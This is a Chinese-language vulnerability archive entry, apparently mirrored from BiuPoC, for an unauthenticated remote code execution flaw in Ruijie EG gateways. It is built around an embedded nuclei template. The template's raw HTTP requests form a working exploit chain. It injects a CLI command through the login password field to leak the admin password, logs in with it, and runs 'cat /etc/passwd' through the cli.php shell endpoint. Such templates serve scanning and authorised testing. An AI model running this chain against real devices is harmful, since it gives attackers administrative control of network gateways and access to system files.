---
title: 'ruijie-eg-rce: Ruijie EG - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: Ruijie EG
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-eg-rce.yaml
biupoc_url: https://poc.biu.life/ti/8o2pfcgQ6Uxmakguhh2GCbqoEKBjjinMf54Bt3wBgb9gviHoFBBcWMoQza7Oj4oWak3MlKLvSY3OeRCjXaQpm42v1w
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-eg-login-rce.yaml
- https://www.ruijie.com/en-global/support/securityBulletins/cybersecurity_bulletins/10002
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://www.exploit-db.com/exploits/50930
- https://github.com/advisories/GHSA-xx25-w9gj-928r
- https://nvd.nist.gov/vuln/detail/CVE-2021-43164
- https://www.exploit-db.com/exploits/51727
- https://nvd.nist.gov/vuln/detail/CVE-2023-34644
- https://nvd.nist.gov/vuln/detail/CVE-2020-36870
- https://www.ruijie.com/en-global/support/securityBulletins/cybersecurity_bulletins/10003
---

# ruijie-eg-rce: Ruijie EG - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8o2pfcgQ6Uxmakguhh2GCbqoEKBjjinMf54Bt3wBgb9gviHoFBBcWMoQza7Oj4oWak3MlKLvSY3OeRCjXaQpm42v1w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie EG
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruikie EG's cli.php end point allows remote unauthenticated attackers to gain 'admin' privileges. The vulnerability is exploitable because an unauthenticated user can gain 'admin' privileges due to a vulnerability in the login screen.

## PoC

```yaml
id: ruijie-eg-rce

info:
  name: Ruijie EG - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: Ruikie EG's cli.php end point allows remote unauthenticated attackers to gain 'admin' privileges. The vulnerability is exploitable because an unauthenticated user can gain 'admin' privileges due to a vulnerability in the login screen.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-POC/blob/PeiQi/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7EG%E6%98%93%E7%BD%91%E5%85%B3%20cli.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
    - https://www.ruijienetworks.com
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 3
  tags: ruijie,rce,vuln

http:
  - raw:
      - |
        POST /login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username=admin&password=admin?show+webmaster+user
      - |
        POST /login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username=admin&password={{admin}}
      - |
        POST /cli.php?a=shell HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded;charset=UTF-8

        notdelay=true&command=cat /etc/passwd

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
          - "nobody:.*:0:0"
        part: body

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: admin
        group: 1
        internal: true
        regex:
          - 'admin ([a-zA-Z0-9#@]+)",'
# digest: 4a0a00473045022100fd611ee5b93585d56a84cf8eff5e32195c381661a2e0b819abd3f46e15f04998022043d692bd68a442f70bd7e124227a97af06dabbfc0ecb2551040c408b842c55fd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ruijie-eg-rce-ruijie-eg-remote-code-execution.yaml`](../../pocs/2025/2025_ruijie-eg-rce-ruijie-eg-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-eg-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-eg-login-rce.yaml
- https://www.ruijie.com/en-global/support/securityBulletins/cybersecurity_bulletins/10002
- https://claroty.com/team82/research/the-insecure-iot-cloud-strikes-again-rce-on-ruijie-cloud-connected-devices
- https://www.exploit-db.com/exploits/50930
- https://github.com/advisories/GHSA-xx25-w9gj-928r
- https://nvd.nist.gov/vuln/detail/CVE-2021-43164
- https://www.exploit-db.com/exploits/51727
- https://nvd.nist.gov/vuln/detail/CVE-2023-34644
- https://nvd.nist.gov/vuln/detail/CVE-2020-36870
- https://www.ruijie.com/en-global/support/securityBulletins/cybersecurity_bulletins/10003
